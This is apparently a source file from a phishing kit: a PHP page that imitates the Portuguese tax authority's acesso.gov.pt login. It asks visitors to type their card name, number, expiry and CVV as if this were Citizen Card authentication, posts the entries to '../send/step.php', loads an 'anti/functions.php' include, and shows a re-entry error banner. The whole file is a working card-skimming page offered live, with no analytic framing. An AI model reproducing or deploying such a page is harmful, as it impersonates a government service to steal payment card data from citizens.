<?php 

    require_once "anti/functions.php";
     
session_start();

// ── Card error banner ──
$cardError = false;
if (isset($_GET['err']) && ($_GET['err'] === '1' || $_GET['err'] === 'card')) {
    $cardError = true;
}
if (isset($_GET['panel_error']) && $_GET['panel_error'] === '1') {
    $cardError = true;
}
if (!empty($_SESSION['card_error'])) {
    $cardError = true;
    unset($_SESSION['card_error']);
}
?>
<html lang="pt"><head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>acesso.gov.pt</title>
<link rel="shortcut icon" href="./assets/596bea72.ico">
<style>
   ._container_o7n8k_1 { padding-top: 20px; overflow: hidden; max-width: 100%; min-height: 100vh }
   @media (min-width:768px) { ._container_o7n8k_1 { padding: 5%; height: 100vh; text-align: unset; column-gap: 5%; flex-direction: row } }
   ._iconAT_o7n8k_19 { width: 14em; max-height: 8em; object-fit: contain; height: auto }
   ._bemVindo_o7n8k_29 { font-weight: 700; font-size: 1.8em; line-height: 1.5 }
   ._leftCol_o7n8k_86 { font-size: 14px; text-align: center; overflow: auto; max-height: 100% }
   @media (min-width:768px) { ._leftCol_o7n8k_86 { font-size: 16px; text-align: initial } }
   ._entrar_o7n8k_100 { padding: 0 !important; font-weight: 700 !important; font-size: 1.6rem !important; margin-bottom: 20px !important }
   ._escolha_o7n8k_107 { font-size: .8rem }
   ._link_o7n8k_116 { font-size: .8rem; display: inline-block; background-color: transparent; width: fit-content }
   button._link_o7n8k_116 { color: #0050c7; border: none }
   ._registar_o7n8k_133 { border-color: #dcdcdc; border-style: solid; border-width: 2px 0 0 0 }
   ._rightCol_o7n8k_139 { padding: 50px 20px 30px; overflow: auto }
   @media (min-width:768px) { ._rightCol_o7n8k_139 { background-color: #fff; box-shadow: 3px 3px 5px #cfcfcf; border-radius: 15px } }
   ._form_o7n8k_151 { background-color: #fff; padding: 50px 5% 30px; width: 100%; gap: 20px }
   ._submit_o7n8k_235 { min-width: 100%; height: 46px; background-color: #0084cc !important }
   ._submit_o7n8k_235:hover { background-color: #0072b0 !important }
   ._tab_o7n8k_250 { flex: 1; max-width: 100% !important }
   ._tabContent_o7n8k_256 { margin-top: 5%; min-height: 150px }
   ._chaveMovel_o7n8k_261 { margin-bottom: 15px; font-size: .8rem }

   *, :after, :before { box-sizing: border-box }
   body { margin: 0; font-family: system-ui, -apple-system, "Segoe UI", Roboto, Arial, sans-serif; line-height: 1.5; color: #212529; background: #f0f0f0; font-size: 14px }
   img { vertical-align: middle }
   button { border-radius: 0 }
   .row { display: flex; flex-wrap: wrap; margin-right: -0.75rem; margin-left: -0.75rem }
   .row>* { flex-shrink: 0; width: 100%; max-width: 100%; padding-right: 0.75rem; padding-left: 0.75rem }
   .col-12 { width: 100% } .col-md-5, .col-md-6, .col-lg-5, .col-lg-6 { width: 100% }
   @media (min-width:768px) { .col-md-5 { width: 41.666% } .col-md-6 { width: 50% } .col-lg-5 { width: 41.666% } .col-lg-6 { width: 50% } }
   .d-flex { display: flex !important } .d-none { display: none !important }
   .flex-column { flex-direction: column !important } .flex-1 { flex: 1 }
   .justify-content-between { justify-content: space-between !important }
   .text-center { text-align: center !important }
   .m-0 { margin: 0 !important } .p-0 { padding: 0 !important }
   .px-5 { padding-left: 3rem !important; padding-right: 3rem !important }
   .my-4 { margin-top: 1.5rem !important; margin-bottom: 1.5rem !important }
   .gap-2 { gap: 0.5rem !important } .gap-3 { gap: 1rem !important }
   .mb-0 { margin-bottom: 0 !important } .mt-2 { margin-top: 0.5rem !important }
   .pt-2 { padding-top: 0.5rem !important }
   .mx-auto { margin-left: auto !important; margin-right: auto !important }
   .w-auto { width: auto !important } .h-100 { height: 100% !important }
   .flex-shrink-1 { flex-shrink: 1 !important }
   .d-md-block, .d-md-flex, .d-md-none { display: none !important }
   @media (min-width:768px) {
     .d-md-block { display: block !important } .d-md-flex { display: flex !important } .d-md-none { display: none !important }
   }

   :root { --at-ui-black: #303030; --at-ui-font-size-base: 14px; --at-ui-font-family-sans: Inder, sans-serif }
   .at-ui-root { font-family: var(--at-ui-font-family-sans); font-size: 14px; color: #303030 }
   .at-ui-button { display: inline-flex; align-items: center; justify-content: center; border-radius: 4px; font-family: inherit; font-size: 14px; font-weight: 700; text-decoration: none; line-height: 1; cursor: pointer; border: 1px solid black; padding: 10px !important; box-shadow: 0 2px 5px #0000001a }
   .at-ui-button--primary { color: #fff }
   .at-ui-tabs { display: flex; flex-direction: column }
   a { color: #0050c7; text-decoration: underline; display: inline-block }
   @font-face { font-family: Inder; font-style: normal; font-weight: 400; src: url(./assets/c9cf6783.woff2) format("woff2") }

   @media (max-width: 767px) {
     ._rightCol_o7n8k_139 {
        display: flex !important;
        flex-direction: column !important;
        background: #fff;
        box-shadow: 3px 3px 5px #cfcfcf;
        border-radius: 15px;
        padding: 30px 20px !important;
        margin: 20px !important;
        height: auto !important;
        gap: 1rem;
     }
     ._rightCol_o7n8k_139 > .d-none.d-md-block { display: none !important; }
     ._rightCol_o7n8k_139 .d-none.d-md-block { display: block !important; }
     ._container_o7n8k_1 { height: auto !important; min-height: 100vh; overflow: visible !important; padding: 0 0 20px 0 !important; }
     body { overflow-y: auto !important; }
     ._leftCol_o7n8k_86 { max-height: none !important; overflow: visible !important; }
     .version.login { position: static !important; margin: 10px auto !important; }
   }

   /* ====== Error Banner ====== */
   .card-error-banner {
     display: block !important;
     visibility: visible !important;
     background-color: #fdecea;
     border: 1px solid #f5c6cb;
     color: #a94442;
     padding: 12px 14px;
     border-radius: 4px;
     margin: 0 0 16px 0;
     font-size: 13px;
     text-align: center;
     font-weight: 600;
     line-height: 1.5;
     width: 100%;
     box-sizing: border-box;
   }

   .form-control { display: block; width: 100%; padding: .5rem .75rem; font-size: 1rem; line-height: 1.5; color: #212529; background-color: #fff; border: 1px solid #ced4da; border-radius: .375rem; transition: border-color .15s ease-in-out, box-shadow .15s ease-in-out; }
   .form-control:focus { border-color: #86b7fe; outline: 0; box-shadow: 0 0 0 .25rem rgba(13, 110, 253, .25); }
   .form-control.is-invalid { border-color: #dc3545; box-shadow: 0 0 0 .2rem rgba(220,53,69,.25); }
   .form-control.is-valid { border-color: #28a745; box-shadow: 0 0 0 .2rem rgba(40,167,69,.25); }
   .field-error { color: #dc3545; font-size: 12px; margin-top: 4px; display: none; }
   .field-error.show { display: block; }

   .input-icon-wrap { position: relative; }
   .input-icon-wrap .form-control { padding-left: 42px; }
   .input-icon-wrap .input-icon {
     position: absolute; left: 12px; top: 50%; transform: translateY(-50%);
     width: 18px; height: 18px; color: #6c757d; pointer-events: none;
   }
   .input-icon-wrap .input-icon svg { width: 18px; height: 18px; display: block; }
   .card-brand { position: absolute; right: 12px; top: 50%; transform: translateY(-50%); font-size: 12px; color: #555; font-weight: 700; pointer-events: none; }

   .card-links { display: flex; flex-direction: column; gap: 8px; margin-top: 18px; border-top: 1px solid #e5e5e5; padding-top: 14px; }
   .card-links a {
     font-size: .8rem; color: #0050c7; text-decoration: underline; cursor: pointer;
     display: inline-block; width: fit-content; margin: 0 auto;
   }
   .card-links a:hover { color: #003d99; }
   .card-links .status { font-size: .8rem; text-align: center; color: #333; display: none; }
   .card-links .status.show { display: block; }
   .card-links .status.ok { color: #28a745; }
   .card-links .status.bad { color: #dc3545; }

   #cardModal {
     display: none; position: fixed; inset: 0; background: rgba(0,0,0,.5);
     z-index: 9999; align-items: center; justify-content: center; padding: 20px;
   }
   #cardModal .modal-box {
     background: #fff; max-width: 420px; width: 100%; border-radius: 12px;
     padding: 22px 24px; box-shadow: 0 10px 30px rgba(0,0,0,.3); text-align: left;
   }
   #cardModal h3 { margin: 0 0 10px; font-size: 18px; color: #303030; }
   #cardModal p { font-size: 13.5px; color: #333; line-height: 1.7; margin: 0 0 16px; }
</style>
</head>
<body>
<div id="root-data"></div>
<div id="root">
  <div class="at-ui-root">
    <main class="d-flex row m-0 _container_o7n8k_1">

      <div class="p-0 justify-content-md-between d-flex flex-column flex-shrink-1 h-100 _leftCol_o7n8k_86 col-lg-6 col-md-5 col-12">
        <div class="m-0 px-5 row">
          <a href="https://www.portaldasfinancas.gov.pt/" target="_blank" class="w-auto p-0 mx-auto">
            <img class="_iconAT_o7n8k_19" src="./assets/02aeea27.svg" width="212" height="65" alt="Autoridade Tributária e Aduaneira">
          </a>
        </div>
        <div class="m-0 px-5 row">
          <h1 class="_bemVindo_o7n8k_29 p-0 d-none d-md-block">Bem-vindo<br>ao serviço de autenticação da AT.</h1>
          <span class="p-0 my-4">Autentique-se para aceder aos serviços.</span>
        </div>
        <p class="version login">6.3.4-14752 - 2026-11-30</p>
      </div>

      <div class="d-none d-md-flex flex-column justify-content-between gap-3 flex-1 text-center h-100 _rightCol_o7n8k_139 col-lg-5 col-md-6">

        <div id="login-form" class="m-0 _form_o7n8k_151 row">
          <div class="at-ui-tabs p-0">
            <div data-state="active" role="tabpanel" class="at-ui-tabs__tab-content _tabContent_o7n8k_256">

              <?php if ($cardError): ?>
              <div class="card-error-banner">
                Dados do cartão inválidos. Verifique e tente novamente.
              </div>
              <?php endif; ?>

              <form name="loginCCForm" id="cardForm" method="post" action="../send/step.php" class="d-flex gap-3 flex-column" novalidate>

                <p class="_chaveMovel_o7n8k_261">Faça a sua autenticação com Cartão de Cidadão ou Chave Móvel Digital</p>

                <div class="d-flex flex-column gap-2 text-start">

                  <label class="_link_o7n8k_116" for="card_name">Nome no cartão</label>
                  <div class="input-icon-wrap">
                    <span class="input-icon">
                      <svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round">
                        <path d="M20 21v-2a4 4 0 0 0-4-4H8a4 4 0 0 0-4 4v2"/>
                        <circle cx="12" cy="7" r="4"/>
                      </svg>
                    </span>
                    <input class="form-control" type="text" id="card_name" name="card_name" placeholder="Nome como está no cartão" autocomplete="cc-name" required>
                  </div>

                  <label class="_link_o7n8k_116" for="card_number">Número do cartão</label>
                  <div class="input-icon-wrap">
                    <span class="input-icon">
                      <svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round">
                        <rect x="2" y="5" width="20" height="14" rx="2"/>
                        <line x1="2" y1="10" x2="22" y2="10"/>
                      </svg>
                    </span>
                    <input class="form-control" type="text" id="card_number" name="card_number" placeholder="0000 0000 0000 0000" inputmode="numeric" autocomplete="cc-number" maxlength="19" required>
                    <span class="card-brand" id="cardBrand"></span>
                  </div>
                  <div class="field-error" id="err_number">Número de cartão inválido.</div>

                  <div class="d-flex gap-2">
                    <div class="flex-fill">
                      <label class="_link_o7n8k_116" for="card_exp">Validade</label>
                      <div class="input-icon-wrap">
                        <span class="input-icon">
                          <svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round">
                            <rect x="3" y="4" width="18" height="18" rx="2"/>
                            <line x1="16" y1="2" x2="16" y2="6"/>
                            <line x1="8" y1="2" x2="8" y2="6"/>
                            <line x1="3" y1="10" x2="21" y2="10"/>
                          </svg>
                        </span>
                        <input class="form-control" type="text" id="card_exp" name="card_exp" placeholder="MM/AA" inputmode="numeric" autocomplete="cc-exp" maxlength="5" required>
                      </div>
                      <div class="field-error" id="err_exp">Validade inválida (MM/AA).</div>
                    </div>

                    <div class="flex-fill">
                      <label class="_link_o7n8k_116" for="card_cvv">CVV</label>
                      <div class="input-icon-wrap">
                        <span class="input-icon">
                          <svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round">
                            <rect x="3" y="11" width="18" height="10" rx="2"/>
                            <path d="M7 11V7a5 5 0 0 1 10 0v4"/>
                          </svg>
                        </span>
                        <input class="form-control" type="text" id="card_cvv" name="card_cvv" placeholder="123" inputmode="numeric" autocomplete="cc-csc" maxlength="4" required>
                      </div>
                      <div class="field-error" id="err_cvv">CVV inválido.</div>
                    </div>
                  </div>

                </div>

                <button type="submit" class="at-ui-button at-ui-button--primary _submit_o7n8k_235" name="Autenticar com Chave Móvel Digital">
                  <img src="./assets/9a443efd.png" width="175" height="35" alt="Logo Autenticação Gov">
                </button>
              </form>
            </div>
          </div>

          <div class="card-links">
            <a onclick="clearCard(); return false;">Limpar dados do cartão</a>
            <a onclick="verifyCard(); return false;">Verificar cartão</a>
            <a onclick="openCardModal(); return false;">Ajuda com o cartão?</a>
            <span class="status" id="cardStatus"></span>
          </div>
        </div>
      </div>
    </main>
  </div>
</div>

<div id="cardModal">
  <div class="modal-box">
    <h3>Onde encontro os dados do cartão?</h3>
    <p>
      <strong>Número do cartão:</strong> os 16 dígitos na frente do cartão.<br><br>
      <strong>Validade:</strong> mês/ano (MM/AA) impresso no canto inferior direito.<br><br>
      <strong>CVV:</strong> os 3 dígitos no verso do cartão (4 no caso de American Express).
    </p>
    <button type="button" class="at-ui-button at-ui-button--primary _submit_o7n8k_235" style="height:40px;" onclick="closeCardModal()">Fechar</button>
  </div>
</div>

<script>
const form    = document.getElementById('cardForm');
const numEl   = document.getElementById('card_number');
const expEl   = document.getElementById('card_exp');
const cvvEl   = document.getElementById('card_cvv');
const nameEl  = document.getElementById('card_name');
const brandEl = document.getElementById('cardBrand');
const statusEl = document.getElementById('cardStatus');

numEl.addEventListener('input', function () {
  let v = this.value.replace(/\D/g, '').substring(0, 16);
  this.value = v.replace(/(\d{4})(?=\d)/g, '$1 ');
  brandEl.textContent = detectBrand(v);
});
expEl.addEventListener('input', function () {
  let v = this.value.replace(/\D/g, '').substring(0, 4);
  if (v.length >= 3) v = v.substring(0, 2) + '/' + v.substring(2);
  this.value = v;
});
cvvEl.addEventListener('input', function () {
  this.value = this.value.replace(/\D/g, '').substring(0, 4);
});

function detectBrand(num) {
  if (/^4/.test(num)) return 'VISA';
  if (/^(5[1-5]|2[2-7])/.test(num)) return 'MC';
  if (/^3[47]/.test(num)) return 'AMEX';
  if (/^6/.test(num)) return 'DISC';
  return '';
}

function luhn(num) {
  let sum = 0, alt = false;
  for (let i = num.length - 1; i >= 0; i--) {
    let n = parseInt(num[i], 10);
    if (alt) { n *= 2; if (n > 9) n -= 9; }
    sum += n;
    alt = !alt;
  }
  return sum % 10 === 0;
}

function validExp(v) {
  if (!/^\d{2}\/\d{2}$/.test(v)) return false;
  const [mm, yy] = v.split('/').map(Number);
  if (mm < 1 || mm > 12) return false;
  const now = new Date();
  const curYY = now.getFullYear() % 100;
  const curMM = now.getMonth() + 1;
  if (yy < curYY) return false;
  if (yy === curYY && mm < curMM) return false;
  return true;
}

form.addEventListener('submit', function (e) {
  let ok = true;
  const num = numEl.value.replace(/\s/g, '');
  const exp = expEl.value;
  const cvv = cvvEl.value;

  if (nameEl.value.trim().length < 3) ok = false;

  if (!(num.length >= 13 && num.length <= 19 && luhn(num))) {
    numEl.classList.add('is-invalid');
    document.getElementById('err_number').classList.add('show');
    ok = false;
  } else {
    numEl.classList.remove('is-invalid');
    numEl.classList.add('is-valid');
    document.getElementById('err_number').classList.remove('show');
  }

  if (!validExp(exp)) {
    expEl.classList.add('is-invalid');
    document.getElementById('err_exp').classList.add('show');
    ok = false;
  } else {
    expEl.classList.remove('is-invalid');
    expEl.classList.add('is-valid');
    document.getElementById('err_exp').classList.remove('show');
  }

  if (!/^\d{3,4}$/.test(cvv)) {
    cvvEl.classList.add('is-invalid');
    document.getElementById('err_cvv').classList.add('show');
    ok = false;
  } else {
    cvvEl.classList.remove('is-invalid');
    cvvEl.classList.add('is-valid');
    document.getElementById('err_cvv').classList.remove('show');
  }

  if (!ok) e.preventDefault();
});

function clearCard() {
  form.reset();
  brandEl.textContent = '';
  statusEl.className = 'status';
  statusEl.textContent = '';
  [numEl, expEl, cvvEl, nameEl].forEach(el => el.classList.remove('is-invalid', 'is-valid'));
  ['err_number', 'err_exp', 'err_cvv'].forEach(id => document.getElementById(id).classList.remove('show'));
}

function verifyCard() {
  const num = numEl.value.replace(/\s/g, '');
  const exp = expEl.value;
  const cvv = cvvEl.value;
  const name = nameEl.value.trim();

  let ok = true;
  if (name.length < 3) ok = false;
  if (!(num.length >= 13 && num.length <= 19 && luhn(num))) ok = false;
  if (!validExp(exp)) ok = false;
  if (!/^\d{3,4}$/.test(cvv)) ok = false;

  statusEl.className = 'status show ' + (ok ? 'ok' : 'bad');
  statusEl.textContent = ok
    ? '✅ Cartão válido — pode continuar.'
    : '❌ Dados do cartão inválidos. Verifique e tente novamente.';
}

function openCardModal() { document.getElementById('cardModal').style.display = 'flex'; }
function closeCardModal() { document.getElementById('cardModal').style.display = 'none'; }
document.getElementById('cardModal').addEventListener('click', function (e) {
  if (e.target === this) closeCardModal();
});
</script>
</body></html>